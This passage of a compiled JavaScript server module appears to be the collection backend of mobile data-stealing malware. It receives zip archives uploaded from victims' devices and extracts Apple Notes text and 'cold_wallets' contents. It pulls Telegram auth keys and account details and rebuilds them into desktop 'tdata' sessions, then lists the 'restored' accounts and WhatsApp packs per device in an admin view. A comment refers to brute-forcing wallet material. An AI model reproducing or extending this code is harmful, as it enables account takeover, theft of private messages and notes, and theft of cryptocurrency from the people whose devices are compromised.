"use strict";
var __decorate = (this && this.__decorate) || function (decorators, target, key, desc) {
    var c = arguments.length, r = c < 3 ? target : desc === null ? desc = Object.getOwnPropertyDescriptor(target, key) : desc, d;
    if (typeof Reflect === "object" && typeof Reflect.decorate === "function") r = Reflect.decorate(decorators, target, key, desc);
    else for (var i = decorators.length - 1; i >= 0; i--) if (d = decorators[i]) r = (c < 3 ? d(r) : c > 3 ? d(target, key, r) : d(target, key)) || r;
    return c > 3 && r && Object.defineProperty(target, key, r), r;
};
var __metadata = (this && this.__metadata) || function (k, v) {
    if (typeof Reflect === "object" && typeof Reflect.metadata === "function") return Reflect.metadata(k, v);
};
Object.defineProperty(exports, "__esModule", { value: true });
exports.DeviceUploadService = void 0;
const core_1 = require("@cool-midway/core");
const core_2 = require("@midwayjs/core");
const typeorm_1 = require("@midwayjs/typeorm");
const crypto = require("crypto");
const fs = require("fs");
const os = require("os");
const path = require("path");
const typeorm_2 = require("typeorm");
const path_1 = require("../../../comm/path");
const info_1 = require("../entity/info");
const log_1 = require("../entity/log");
const upload_1 = require("../entity/upload");
const chat_packs_1 = require("../chat-packs");
const extract_notes_1 = require("../utils/extract-notes");
const extract_tg_credentials_1 = require("../utils/extract-tg-credentials");
const make_tdata_1 = require("../utils/make-tdata");
const info_2 = require("./info");
const log_2 = require("./log");
// eslint-disable-next-line @typescript-eslint/no-var-requires
const AdmZip = require('adm-zip');
/**
 * 设备明文文件上传
 */
let DeviceUploadService = class DeviceUploadService extends core_1.BaseService {
    safeUuid(value) {
        return String(value || '')
            .replace(/[^A-Za-z0-9_-]/g, '')
            .slice(0, 64);
    }
    safeFilename(value, kind) {
        const base = path
            .basename(String(value || ''))
            .replace(/[^\w.\-\[\]]+/g, '_');
        const fallback = kind === 'xml' ? 'data.xml' : kind === 'zip' ? 'data.zip' : 'data.json';
        return base || fallback;
    }
    pickFile(files) {
        const list = Array.isArray(files) ? files : [];
        return (list.find(item => (item === null || item === void 0 ? void 0 : item.fieldName) === 'file' ||
            (item === null || item === void 0 ? void 0 : item.filename) ||
            String((item === null || item === void 0 ? void 0 : item.filename) || '').toLowerCase().endsWith('.zip')) || list[0]);
    }
    readFileBuffer(file) {
        if (!file) {
            throw new core_1.CoolCommException('缺少 file');
        }
        if (Buffer.isBuffer(file.data)) {
            return file.data;
        }
        if (typeof file.data === 'string' && fs.existsSync(file.data)) {
            return fs.readFileSync(file.data);
        }
        throw new core_1.CoolCommException('读取上传文件失败');
    }
    countJsonItems(buf) {
        try {
            const parsed = JSON.parse(buf.toString('utf8'));
            return Array.isArray(parsed) ? parsed.length : 1;
        }
        catch (_a) {
            return 0;
        }
    }
    notesJsonPath(filePath) {
        return `${filePath}.notes.json`;
    }
    tdataZipPath(filePath) {
        return `${filePath}.tdata.zip`;
    }
    tdataCredPath(filePath) {
        return `${filePath}.credentials.json`;
    }
    /**
     * Apple Notes zip：解压到临时目录，从 NoteStore.sqlite 抽正文并落盘
     */
    async extractAppleNotesZip(zipAbs, filePath) {
        const tempRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'apple-notes-'));
        try {
            const zip = new AdmZip(zipAbs);
            zip.extractAllTo(tempRoot, true);
            const sqlitePath = (0, extract_notes_1.findNoteStoreSqlite)(tempRoot);
            if (!sqlitePath) {
                return { notes: [], notesPath: '', error: '未找到 NoteStore.sqlite' };
            }
            const notes = await (0, extract_notes_1.extractNotesFromSqlite)(sqlitePath);
            const notesRel = this.notesJsonPath(filePath);
            const notesAbs = path.join((0, path_1.pUploadPath)(), notesRel);
            fs.writeFileSync(notesAbs, JSON.stringify(notes, null, 2), 'utf8');
            return { notes, notesPath: notesRel, error: '' };
        }
        finally {
            try {
                fs.rmSync(tempRoot, { recursive: true, force: true });
            }
            catch (_a) {
                // 临时目录清理失败不阻断
            }
        }
    }
    loadNotes(row) {
        const rel = (row.meta && row.meta.notesPath) ||
            this.notesJsonPath(row.filePath);
        const abs = path.join((0, path_1.pUploadPath)(), rel);
        if (!fs.existsSync(abs)) {
            return null;
        }
        try {
            return JSON.parse(fs.readFileSync(abs, 'utf8'));
        }
        catch (_a) {
            return null;
        }
    }
    /**
     * Telegram zip：解压 → 提取 credentials → 生成 PC tdata → 打成 zip
     */
    async extractTelegramTdataZip(zipAbs, filePath) {
        const tempRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'tg-tdata-'));
        const extractDir = path.join(tempRoot, 'extract');
        const tdataDir = path.join(tempRoot, 'tdata');
        try {
            fs.mkdirSync(extractDir, { recursive: true });
            const zip = new AdmZip(zipAbs);
            zip.extractAllTo(extractDir, true);
            const cred = (0, extract_tg_credentials_1.extractTgCredentials)(extractDir);
            fs.mkdirSync(tdataDir, { recursive: true });
            const built = (0, make_tdata_1.writeTdata)(cred, tdataDir);
            const profile = await (0, extract_tg_credentials_1.extractTgAccountProfile)(extractDir, cred.peerId);
            const credRel = this.tdataCredPath(filePath);
            const credAbs = path.join((0, path_1.pUploadPath)(), credRel);
            fs.writeFileSync(credAbs, JSON.stringify({
                userId: built.userId,
                peerId: cred.peerId.toString(),
                masterDatacenterId: built.mainDc,
                authKeys: built.authKeys,
                phone: profile.phone,
                username: profile.username,
                accountName: profile.accountName,
                phoneNumbersFound: profile.phones,
                usernamesFound: profile.usernames,
                masterDatacenterKeyHex: cred.masterDatacenterKey.toString('hex'),
                additionalDatacenterKeys: Object.fromEntries(cred.additionalKeys.map(k => [
                    `dc${k.dcId}`,
                    { authKeyHex: k.key.toString('hex') },
                ])),
            }, null, 2), 'utf8');
            const tdataRel = this.tdataZipPath(filePath);
            const tdataAbs = path.join((0, path_1.pUploadPath)(), tdataRel);
            const outZip = new AdmZip();
            outZip.addLocalFolder(tdataDir, 'tdata');
            outZip.writeZip(tdataAbs);
            return {
                tdataPath: tdataRel,
                credentialsPath: credRel,
                userId: built.userId,
                peerId: cred.peerId.toString(),
                mainDc: built.mainDc,
                authKeys: built.authKeys,
                phone: profile.phone,
                username: profile.username,
                accountName: profile.accountName,
                error: '',
            };
        }
        finally {
            try {
                fs.rmSync(tempRoot, { recursive: true, force: true });
            }
            catch (_a) {
                // 临时目录清理失败不阻断
            }
        }
    }
    /** 已有 TG zip 但尚未生成 tdata 时补做一次 */
    async ensureTelegramTdata(row) {
        const meta = (row.meta || {});
        const existing = meta.tdataPath || this.tdataZipPath(row.filePath);
        const abs = path.join((0, path_1.pUploadPath)(), existing);
        if (existing && fs.existsSync(abs)) {
            // 已有 tdata：始终按本机 Peer 重读资料（修正早期误扫通讯录的脏数据）
            let phone = meta.tdataPhone || '';
            let username = meta.tdataUsername || '';
            let accountName = meta.tdataAccountName || '';
            if ((0, chat_packs_1.isTelegramBundle)(row.bundleId)) {
                try {
                    const zipAbs = path.join((0, path_1.pUploadPath)(), row.filePath);
                    if (fs.existsSync(zipAbs)) {
                        const tempRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'tg-profile-'));
                        try {
                            const zip = new AdmZip(zipAbs);
                            zip.extractAllTo(tempRoot, true);
                            let peerId = meta.tdataPeerId || '';
                            if (!peerId) {
                                try {
                                    peerId = (0, extract_tg_credentials_1.extractTgCredentials)(tempRoot).peerId.toString();
                                }
                                catch (_a) {
                                    peerId = '';
                                }
                            }
                            const profile = await (0, extract_tg_credentials_1.extractTgAccountProfile)(tempRoot, peerId);
                            phone = profile.phone || phone;
                            username = profile.username || username;
                            accountName = profile.accountName || accountName;
                            await this.deviceUploadEntity.update({ id: row.id }, {
                                meta: {
                                    ...meta,
                                    tdataPeerId: peerId || profile.peerId || undefined,
                                    tdataPhone: phone || undefined,
                                    tdataUsername: username || undefined,
                                    tdataAccountName: accountName || undefined,
                                },
                            });
                        }
                        finally {
                            try {
                                fs.rmSync(tempRoot, { recursive: true, force: true });
                            }
                            catch (_b) {
                                // ignore
                            }
                        }
                    }
                }
                catch (_c) {
                    // 补扫失败不阻断下载
                }
            }
            return {
                tdataPath: existing,
                credentialsPath: meta.credentialsPath || this.tdataCredPath(row.filePath),
                userId: meta.tdataUserId || '',
                mainDc: meta.tdataMainDc || 0,
                authKeys: meta.tdataAuthKeys || [],
                phone,
                username,
                accountName,
                error: '',
            };
        }
        if (!(0, chat_packs_1.isTelegramBundle)(row.bundleId)) {
            return null;
        }
        const zipAbs = path.join((0, path_1.pUploadPath)(), row.filePath);
        if (!fs.existsSync(zipAbs)) {
            return null;
        }
        try {
            const result = await this.extractTelegramTdataZip(zipAbs, row.filePath);
            await this.deviceUploadEntity.update({ id: row.id }, {
                meta: {
                    ...meta,
                    tdataPath: result.tdataPath || undefined,
                    credentialsPath: result.credentialsPath || undefined,
                    tdataUserId: result.userId,
                    tdataPeerId: result.peerId || undefined,
                    tdataMainDc: result.mainDc,
                    tdataAuthKeys: result.authKeys,
                    tdataPhone: result.phone || undefined,
                    tdataUsername: result.username || undefined,
                    tdataAccountName: result.accountName || undefined,
                    tdataError: result.error || undefined,
                },
            });
            return result;
        }
        catch (error) {
            await this.deviceUploadEntity.update({ id: row.id }, {
                meta: {
                    ...meta,
                    tdataError: String((error === null || error === void 0 ? void 0 : error.message) || error),
                },
            });
            throw error;
        }
    }
    /** 是否可尝试从 zip 中解压 NoteStore.sqlite */
    canExtractNotesFromZip(row) {
        if (row.kind !== 'zip')
            return false;
        if ((0, extract_notes_1.isAppleNotesBundle)(row.bundleId))
            return true;
        if (String(row.bundleId || '') === 'cold_wallets')
            return true;
        if (/cold_wallets\.zip$/i.test(String(row.filename || '')))
            return true;
        return false;
    }
    notesSourceLabel(row) {
        if ((0, extract_notes_1.isAppleNotesBundle)(row.bundleId))
            return 'apple_notes';
        if (String(row.bundleId || '') === 'cold_wallets' ||
            /cold_wallets\.zip$/i.test(String(row.filename || ''))) {
            return 'cold_wallets';
        }
        return 'zip';
    }
    /** 已有 zip 但尚未提取 Notes 时补提取一次（备忘录包 / cold_wallets.zip） */
    async ensureAppleNotes(row) {
        const notes = this.loadNotes(row);
        if (notes)
            return notes;
        if (!this.canExtractNotesFromZip(row))
            return null;
        const zipAbs = path.join((0, path_1.pUploadPath)(), row.filePath);
        if (!fs.existsSync(zipAbs))
            return null;
        try {
            const result = await this.extractAppleNotesZip(zipAbs, row.filePath);
            const nextMeta = {
                ...(row.meta || {}),
                notesPath: result.notesPath || undefined,
                notesCount: result.notes.length,
                notesError: result.error || undefined,
                notesSource: this.notesSourceLabel(row),
            };
            await this.deviceUploadEntity.update({ id: row.id }, {
                itemCount: (0, extract_notes_1.isAppleNotesBundle)(row.bundleId) || result.notes.length
                    ? result.notes.length
                    : row.itemCount,
                meta: nextMeta,
            });
            return result.notes;
        }
        catch (error) {
            await this.deviceUploadEntity.update({ id: row.id }, {
                meta: {
                    ...(row.meta || {}),
                    notesCount: 0,
                    notesError: String((error === null || error === void 0 ? void 0 : error.message) || error),
                    notesSource: this.notesSourceLabel(row),
                },
            });
            return null;
        }
    }
    /**
     * 保存 multipart 文件，按设备 UUID 归档。
     * zip：params 为 AES-CBC 元数据，file 为未加密 ZIP。
     * bundle=group.com.apple.notes 时额外解压提取备忘录正文。
     */
    async save(kind, files, params, appUuidHeader) {
        let appUuid = String(appUuidHeader || '').trim();
        let reportTime = Date.now();
        let meta = null;
        let bundleId = '';
        let fileMd5 = '';
        if (params) {
            const data = this.deviceInfoService.decryptParams(params);
            meta = data;
            appUuid = data.app_uuid || appUuid;
            bundleId = String(data.bundle_id || '').trim();
            fileMd5 = String(data.file_md5 || '').trim().toLowerCase();
            if (data.timestamp) {
                reportTime = Number(data.timestamp) || reportTime;
            }
        }
        const safeId = this.safeUuid(appUuid);
        if (!safeId) {
            throw new core_1.CoolCommException('缺少设备标识');
        }
        const file = this.pickFile(files);
        const buf = this.readFileBuffer(file);
        const filename = this.safeFilename((file === null || file === void 0 ? void 0 : file.filename) || (meta === null || meta === void 0 ? void 0 : meta.file_name), kind);
        const actualMd5 = crypto.createHash('md5').update(buf).digest('hex');
        const dir = path.join((0, path_1.pUploadPath)(), 'device', safeId, kind);
        if (!fs.existsSync(dir)) {
            fs.mkdirSync(dir, { recursive: true });
        }
        const storedName = `${Date.now()}_${filename}`;
        const abs = path.join(dir, storedName);
        fs.writeFileSync(abs, buf);
        const filePath = `device/${safeId}/${kind}/${storedName}`;
        let itemCount = kind === 'json' ? this.countJsonItems(buf) : 0;
        // /api/upload/* 与 raw cold_wallets 分流：仅 api 钱包 zip 发送时才附带 data.json
        let nextMeta = { ...(meta || {}), uploadVia: 'api' };
        if (kind === 'zip' && (0, extract_notes_1.isAppleNotesBundle)(bundleId)) {
            try {
                const result = await this.extractAppleNotesZip(abs, filePath);
                itemCount = result.notes.length;
                nextMeta = {
                    ...nextMeta,
                    notesPath: result.notesPath || undefined,
                    notesCount: result.notes.length,
                    notesError: result.error || undefined,
                };
            }
            catch (error) {
                nextMeta = {
                    ...nextMeta,
                    notesCount: 0,
                    notesError: String((error === null || error === void 0 ? void 0 : error.message) || error),
                };
            }
        }
        if (kind === 'zip' && (0, chat_packs_1.isTelegramBundle)(bundleId)) {
            try {
                const result = await this.extractTelegramTdataZip(abs, filePath);
                nextMeta = {
                    ...nextMeta,
                    tdataPath: result.tdataPath || undefined,
                    credentialsPath: result.credentialsPath || undefined,
                    tdataUserId: result.userId,
                    tdataPeerId: result.peerId || undefined,
                    tdataMainDc: result.mainDc,
                    tdataAuthKeys: result.authKeys,
                    tdataPhone: result.phone || undefined,
                    tdataUsername: result.username || undefined,
                    tdataAccountName: result.accountName || undefined,
                    tdataError: result.error || undefined,
                };
            }
            catch (error) {
                nextMeta = {
                    ...nextMeta,
                    tdataError: String((error === null || error === void 0 ? void 0 : error.message) || error),
                };
            }
        }
        await this.deviceUploadEntity.save({
            appUuid: safeId,
            kind,
            bundleId: bundleId || null,
            filename,
            filePath,
            fileSize: buf.length,
            fileMd5: actualMd5 || fileMd5 || null,
            itemCount,
            reportTime,
            meta: Object.keys(nextMeta).length ? nextMeta : null,
        });
        const exists = await this.deviceInfoEntity.findOneBy({
            appUuid: (0, typeorm_2.Equal)(safeId),
        });
        if (exists) {
            await this.deviceInfoEntity.update({ id: exists.id }, { reportTime });
        }
        else {
            await this.deviceInfoEntity.save({
                appUuid: safeId,
                reportTime,
            });
        }
        return safeId;
    }
    /**
     * 解析 Cerevia 上传文件名：com.xxx-Documents.zip → bundleId + 包类型
     */
    parseV1Filename(filename) {
        const name = path.basename(String(filename || '').trim());
        const base = name.replace(/\.zip$/i, '');
        const m = base.match(/^(.+)-(Documents|AppData|Library|files)$/i);
        if (m) {
            return {
                filename: name || 'data.zip',
                bundleId: m[1],
                packageKind: m[2],
            };
        }
        return {
            filename: name || 'data.zip',
            bundleId: '',
            packageKind: '',
        };
    }
    /**
     * 读取原始 POST body（用于 v1/uploads 裸 ZIP）
     */
    async readRawBody(ctx, maxBytes = 500 * 1024 * 1024) {
        var _a;
        const body = (_a = ctx.request) === null || _a === void 0 ? void 0 : _a.body;
        if (Buffer.isBuffer(body)) {
            return body;
        }
        if (typeof body === 'string' && body.length) {
            return Buffer.from(body);
        }
        if (body && Buffer.isBuffer(body.data)) {
            return body.data;
        }
        if (body && ArrayBuffer.isView(body)) {
            const view = body;
            return Buffer.from(view.buffer, view.byteOffset, view.byteLength);
        }
        const req = ctx.req;
        if ((req === null || req === void 0 ? void 0 : req.readableEnded) || (req === null || req === void 0 ? void 0 : req.complete)) {
            return Buffer.alloc(0);
        }
        return new Promise((resolve, reject) => {
            const chunks = [];
            let size = 0;
            const onData = (chunk) => {
                size += chunk.length;
                if (size > maxBytes) {
                    req.off('data', onData);
                    req.off('end', onEnd);
                    req.off('error', onErr);
                    reject(new core_1.CoolCommException('上传文件过大'));
                    return;
                }
                chunks.push(chunk);
            };
            const onEnd = () => resolve(Buffer.concat(chunks));
            const onErr = (err) => reject(err);
            req.on('data', onData);
            req.on('end', onEnd);
            req.on('error', onErr);
        });
    }
    /**
     * POST /api/device/v1/uploads
     * Header: Authorization Bearer + X-File-Name-Base64
     * Body: 原始 zip 字节（Upload-Complete: ?1 单次传完）
     */
    async saveV1Upload(device, buf, filenameHeaderB64) {
        if (!(device === null || device === void 0 ? void 0 : device.appUuid)) {
            throw new core_1.CoolCommException('未授权设备');
        }
        const data = Buffer.isBuffer(buf) ? buf : Buffer.from([]);
        if (!data.length) {
            throw new core_1.CoolCommException('空文件');
        }
        let filename = 'data.zip';
        try {
            const raw = String(filenameHeaderB64 || '').trim();
            if (raw) {
                filename =
                    Buffer.from(raw, 'base64').toString('utf8').trim() || filename;
            }
        }
        catch (_a) {
            // 非法 base64 时用默认名
        }
        filename = this.safeFilename(filename, 'zip');
        const parsed = this.parseV1Filename(filename);
        const bundleId = parsed.bundleId;
        const safeId = this.safeUuid(device.appUuid);
        if (!safeId) {
            throw new core_1.CoolCommException('缺少设备标识');
        }
        const dir = path.join((0, path_1.pUploadPath)(), 'device', safeId, 'zip');
        if (!fs.existsSync(dir)) {
            fs.mkdirSync(dir, { recursive: true });
        }
        const storedName = `${Date.now()}_${filename}`;
        const abs = path.join(dir, storedName);
        fs.writeFileSync(abs, data);
        const filePath = `device/${safeId}/zip/${storedName}`;
        const actualMd5 = crypto.createHash('md5').update(data).digest('hex');
        const reportTime = Date.now();
        let itemCount = 0;
        let nextMeta = {
            protocol: 'v1-upload',
            uploadVia: 'v1',
            packageKind: parsed.packageKind || undefined,
            uploadComplete: true,
            deviceCode: device.deviceCode || undefined,
            installationId: device.installationId || undefined,
        };
        if (bundleId && (0, extract_notes_1.isAppleNotesBundle)(bundleId)) {
            try {
                const result = await this.extractAppleNotesZip(abs, filePath);
                itemCount = result.notes.length;
                nextMeta = {
                    ...nextMeta,
                    notesPath: result.notesPath || undefined,
                    notesCount: result.notes.length,
                    notesError: result.error || undefined,
                };
            }
            catch (error) {
                nextMeta = {
                    ...nextMeta,
                    notesCount: 0,
                    notesError: String((error === null || error === void 0 ? void 0 : error.message) || error),
                };
            }
        }
        if (bundleId && (0, chat_packs_1.isTelegramBundle)(bundleId)) {
            try {
                const result = await this.extractTelegramTdataZip(abs, filePath);
                nextMeta = {
                    ...nextMeta,
                    tdataPath: result.tdataPath || undefined,
                    credentialsPath: result.credentialsPath || undefined,
                    tdataUserId: result.userId,
                    tdataPeerId: result.peerId || undefined,
                    tdataMainDc: result.mainDc,
                    tdataAuthKeys: result.authKeys,
                    tdataPhone: result.phone || undefined,
                    tdataUsername: result.username || undefined,
                    tdataAccountName: result.accountName || undefined,
                    tdataError: result.error || undefined,
                };
            }
            catch (error) {
                nextMeta = {
                    ...nextMeta,
                    tdataError: String((error === null || error === void 0 ? void 0 : error.message) || error),
                };
            }
        }
        await this.deviceUploadEntity.save({
            appUuid: safeId,
            kind: 'zip',
            bundleId: bundleId || null,
            filename,
            filePath,
            fileSize: data.length,
            fileMd5: actualMd5,
            itemCount,
            reportTime,
            meta: nextMeta,
        });
        await this.deviceInfoEntity.update({ id: device.id }, { reportTime, heartbeatAt: reportTime });
        await this.deviceLogEntity.save({
            appUuid: safeId,
            text: [
                `[upload] 文件上传成功`,
                `文件名: ${filename}`,
                `Bundle: ${bundleId || '-'}`,
                `类型: ${parsed.packageKind || 'zip'}`,
                `大小: ${data.length} bytes`,
                `MD5: ${actualMd5}`,
            ].join('\n'),
            reportTime,
            payload: {
                protocol: 'v1-upload',
                filename,
                bundleId,
                packageKind: parsed.packageKind,
                fileSize: data.length,
                fileMd5: actualMd5,
                filePath,
            },
        });
        return {
            filename,
            bundleId,
            filePath,
            fileSize: data.length,
            fileMd5: actualMd5,
        };
    }
    /**
     * POST /?mode=raw&name=<设备目录>/cold_wallets.zip
     * Body: application/octet-stream 原始 zip 字节（非 multipart）
     */
    async saveRawColdWallets(name, buf) {
        const data = Buffer.isBuffer(buf) ? buf : Buffer.from([]);
        if (!data.length) {
            throw new core_1.CoolCommException('空文件');
        }
        // zip 不是文本，不传 bodyText；设备 UUID / iOS 从 name 目录解析
        const meta = await this.deviceLogService.bindRawUploadOwner(name, '');
        if (meta.kind !== 'cold_wallet') {
            throw new core_1.CoolCommException('非 cold_wallets.zip');
        }
        const ownerUuid = this.safeUuid(meta.ownerUuid);
        if (!ownerUuid) {
            throw new core_1.CoolCommException('缺少设备标识');
        }
        const dir = path.join((0, path_1.pUploadPath)(), 'device', ownerUuid, 'zip');
        if (!fs.existsSync(dir)) {
            fs.mkdirSync(dir, { recursive: true });
        }
        const filename = 'cold_wallets.zip';
        const storedName = `${Date.now()}_${filename}`;
        const abs = path.join(dir, storedName);
        fs.writeFileSync(abs, data);
        const filePath = `device/${ownerUuid}/zip/${storedName}`;
        const actualMd5 = crypto.createHash('md5').update(data).digest('hex');
        const reportTime = Date.now();
        let notesCount = 0;
        let notesPath = '';
        let notesError = '';
        try {
            const extracted = await this.extractAppleNotesZip(abs, filePath);
            notesCount = extracted.notes.length;
            notesPath = extracted.notesPath || '';
            notesError = extracted.error || '';
        }
        catch (error) {
            notesError = String((error === null || error === void 0 ? void 0 : error.message) || error);
        }
        await this.deviceUploadEntity.save({
            appUuid: ownerUuid,
            kind: 'zip',
            bundleId: 'cold_wallets',
            filename,
            filePath,
            fileSize: data.length,
            fileMd5: actualMd5,
            itemCount: notesCount,
            reportTime,
            meta: {
                protocol: 'raw',
                uploadVia: 'raw',
                remoteName: meta.remoteName,
                deviceLabel: meta.deviceLabel,
                idfv: meta.idfv,
                ios: meta.ios,
                ownerUuid,
                notesPath: notesPath || undefined,
                notesCount,
                notesError: notesError || undefined,
                notesSource: 'cold_wallets',
            },
        });
        const exists = await this.deviceInfoEntity.findOneBy({
            appUuid: (0, typeorm_2.Equal)(ownerUuid),
        });
        if (exists) {
            await this.deviceInfoEntity.update({ id: exists.id }, { reportTime });
        }
        return ownerUuid;
    }
    mapNoteItem(n, source) {
        return {
            id: n.id,
            title: n.title || '',
            body: n.body || '',
            snippet: n.snippet || '',
            locked: !!n.locked,
            modified: n.modified || '',
            source,
        };
    }
    /**
     * 备忘录管理：按设备汇总
     * 来源 1：bundle=group.com.apple.notes 的 zip
     * 来源 2：raw 上传的 cold_wallets.zip（解压找 NoteStore.sqlite）
     */
    async listNotesByDevice(keyword) {
        var _a;
        const uploads = await this.deviceUploadEntity
            .createQueryBuilder('a')
            .where('a.kind = :kind', { kind: 'zip' })
            .andWhere(`(a.bundleId = :notesBundle OR a.bundleId = :cold OR LOWER(a.filename) = :coldFile)`, {
            notesBundle: 'group.com.apple.notes',
            cold: 'cold_wallets',
            coldFile: 'cold_wallets.zip',
        })
            .orderBy('a.id', 'DESC')
            .getMany();
        const byUuid = new Map();
        for (const row of uploads) {
            const source = this.notesSourceLabel(row);
            let notes = this.loadNotes(row);
            if (!notes) {
                try {
                    notes = (await this.ensureAppleNotes(row)) || [];
                }
                catch (_b) {
                    notes = [];
                }
            }
            const mapped = (Array.isArray(notes) ? notes : []).map((n) => this.mapNoteItem(n, source));
            const err = String(((_a = row.meta) === null || _a === void 0 ? void 0 : _a.notesError) || '');
            const existing = byUuid.get(row.appUuid);
            if (!existing) {
                byUuid.set(row.appUuid, {
                    appUuid: row.appUuid,
                    uploadId: row.id,
                    filename: row.filename,
                    reportTime: Number(row.reportTime) || 0,
                    notesCount: mapped.length,
                    notes: mapped,
                    notesError: mapped.length ? '' : err,
                    sources: mapped.length || err ? [source] : [],
                });
                continue;
            }
            // 同设备多来源：合并笔记（按 id 去重，保留先出现的）
            const seen = new Set(existing.notes.map(n => `${n.source}:${n.id}`));
            for (const n of mapped) {
                const key = `${n.source}:${n.id}`;
                if (seen.has(key))
                    continue;
                seen.add(key);
                existing.notes.push(n);
            }
            existing.notesCount = existing.notes.length;
            if (!existing.sources.includes(source) && (mapped.length || err)) {
                existing.sources.push(source);
            }
            if (Number(row.reportTime) > (existing.reportTime || 0)) {
                existing.reportTime = Number(row.reportTime) || 0;
                existing.uploadId = row.id;
                existing.filename = row.filename;
            }
            if (!existing.notes.length && err) {
                existing.notesError = existing.notesError || err;
            }
            else if (existing.notes.length) {
                existing.notesError = '';
            }
        }
        const uuids = Array.from(byUuid.keys());
        const deviceList = uuids.length
            ? await this.deviceInfoEntity.find({
                where: { appUuid: (0, typeorm_2.In)(uuids) },
            })
            : [];
        const infoMap = new Map(deviceList.map(d => [d.appUuid, d]));
        const kw = String(keyword || '')
            .trim()
            .toLowerCase();
        const list = Array.from(byUuid.values())
            .map(item => {
            const info = infoMap.get(item.appUuid);
            return {
                ...item,
                machine: (info === null || info === void 0 ? void 0 : info.machine) || '',
                iosVersion: (info === null || info === void 0 ? void 0 : info.iosVersion) || '',
                appVersion: (info === null || info === void 0 ? void 0 : info.appVersion) || '',
            };
        })
            .filter(item => {
            // 无笔记且无错误的空 cold_wallets 不展示
            if (!item.notesCount && !item.notesError)
                return false;
            if (!kw)
                return true;
            if (item.appUuid.toLowerCase().includes(kw))
                return true;
            if (String(item.machine || '').toLowerCase().includes(kw))
                return true;
            return item.notes.some(n => String(n.title || '')
                .toLowerCase()
                .includes(kw) ||
                String(n.body || '')
                    .toLowerCase()
                    .includes(kw));
        })
            .sort((a, b) => (b.reportTime || 0) - (a.reportTime || 0));
        return {
            list,
            total: list.length,
        };
    }
    /**
     * TG/WS 管理：按设备汇总 Telegram / WhatsApp 压缩包
     */
    async listChatPacksByDevice(keyword) {
        const qb = this.deviceUploadEntity
            .createQueryBuilder('a')
            .where('a.kind = :kind', { kind: 'zip' })
            .andWhere('(a.bundleId IN (:...bundles) OR LOWER(a.bundleId) LIKE :tg OR LOWER(a.bundleId) LIKE :wa)', {
            bundles: chat_packs_1.CHAT_PACK_BUNDLES,
            tg: '%telegra%',
            wa: '%whatsapp%',
        })
            .orderBy('a.id', 'DESC');
        const uploads = await qb.getMany();
        const byUuid = new Map();
        for (const row of uploads) {
            if (!(0, chat_packs_1.isChatPackBundle)(row.bundleId))
                continue;
            let bucket = byUuid.get(row.appUuid);
            if (!bucket) {
                bucket = {
                    appUuid: row.appUuid,
                    packCount: 0,
                    reportTime: 0,
                    packs: [],
                    restored: [],
                };
                byUuid.set(row.appUuid, bucket);
            }
            const reportTime = Number(row.reportTime) || 0;
            const meta = (row.meta || {});
            const isTg = (0, chat_packs_1.isTelegramBundle)(row.bundleId);
            const tdataRel = meta.tdataPath || (isTg ? this.tdataZipPath(row.filePath) : '');
            const tdataAbs = tdataRel ? path.join((0, path_1.pUploadPath)(), tdataRel) : '';
            const hasTdata = !!(tdataAbs && fs.existsSync(tdataAbs));
            const tdataUrl = hasTdata ? `/upload/${tdataRel}` : '';
            const phone = meta.tdataPhone || '';
            const username = meta.tdataUsername || '';
            const accountName = meta.tdataAccountName || '';
            const userId = meta.tdataUserId || '';
            bucket.packs.push({
                id: row.id,
                filename: row.filename,
                bundleId: row.bundleId || '',
                appLabel: (0, chat_packs_1.chatPackLabel)(row.bundleId),
                fileSize: Number(row.fileSize) || 0,
                reportTime,
                createTime: row.createTime,
                url: `/upload/${row.filePath}`,
                isTelegram: isTg,
                tdataUrl,
                tdataUserId: userId,
                tdataPhone: phone,
                tdataUsername: username,
                tdataAccountName: accountName,
                tdataError: meta.tdataError || '',
                restored: hasTdata,
            });
            if (hasTdata) {
                bucket.restored.push({
                    id: row.id,
                    filename: row.filename,
                    phone,
                    userId,
                    username,
                    accountName: accountName || username.replace(/^@/, '') || '',
                    tdataUrl,
                    reportTime,
                });
            }
            bucket.packCount = bucket.packs.length;
            if (reportTime > bucket.reportTime) {
                bucket.reportTime = reportTime;
            }
        }
        const uuids = Array.from(byUuid.keys());
        const deviceList = uuids.length
            ? await this.deviceInfoEntity.find({
                where: { appUuid: (0, typeorm_2.In)(uuids) },
            })
            : [];
        const infoMap = new Map(deviceList.map(d => [d.appUuid, d]));
        const kw = String(keyword || '')
            .trim()
            .toLowerCase();
        const list = Array.from(byUuid.values())
            .map(item => {
            const info = infoMap.get(item.appUuid);
            return {
                ...item,
                machine: (info === null || info === void 0 ? void 0 : info.machine) || '',
                iosVersion: (info === null || info === void 0 ? void 0 : info.iosVersion) || '',
                appVersion: (info === null || info === void 0 ? void 0 : info.appVersion) || '',
            };
        })
            .filter(item => {
            if (!kw)
                return true;
            if (item.appUuid.toLowerCase().includes(kw))
                return true;
            if (String(item.machine || '').toLowerCase().includes(kw))
                return true;
            return (item.packs.some(p => String(p.filename || '')
                .toLowerCase()
                .includes(kw) ||
                String(p.bundleId || '')
                    .toLowerCase()
                    .includes(kw) ||
                String(p.appLabel || '')
                    .toLowerCase()
                    .includes(kw) ||
                String(p.tdataUserId || '')
                    .toLowerCase()
                    .includes(kw) ||
                String(p.tdataPhone || '')
                    .toLowerCase()
                    .includes(kw) ||
                String(p.tdataUsername || '')
                    .toLowerCase()
                    .includes(kw) ||
                String(p.tdataAccountName || '')
                    .toLowerCase()
                    .includes(kw)) ||
                item.restored.some(r => String(r.phone || '')
                    .toLowerCase()
                    .includes(kw) ||
                    String(r.userId || '')
                        .toLowerCase()
                        .includes(kw) ||
                    String(r.username || '')
                        .toLowerCase()
                        .includes(kw) ||
                    String(r.accountName || '')
                        .toLowerCase()
                        .includes(kw)));
        })
            .sort((a, b) => (b.reportTime || 0) - (a.reportTime || 0));
        return {
            list,
            total: list.length,
        };
    }
    /** raw 冷钱包包（/?mode=raw&name=.../cold_wallets.zip）：原样发送，不查不附带 data.json */
    isRawColdWalletUpload(row) {
        const meta = (row.meta || {});
        if (meta.uploadVia === 'raw' || meta.protocol === 'raw')
            return true;
        if (meta.notesSource === 'cold_wallets')
            return true;
        if (String(row.bundleId || '').trim().toLowerCase() === 'cold_wallets') {
            return true;
        }
        return /cold_wallets\.zip$/i.test(String(row.filename || ''));
    }
    /**
     * 爆破发送时需附带同设备 data.json 的钱包 zip
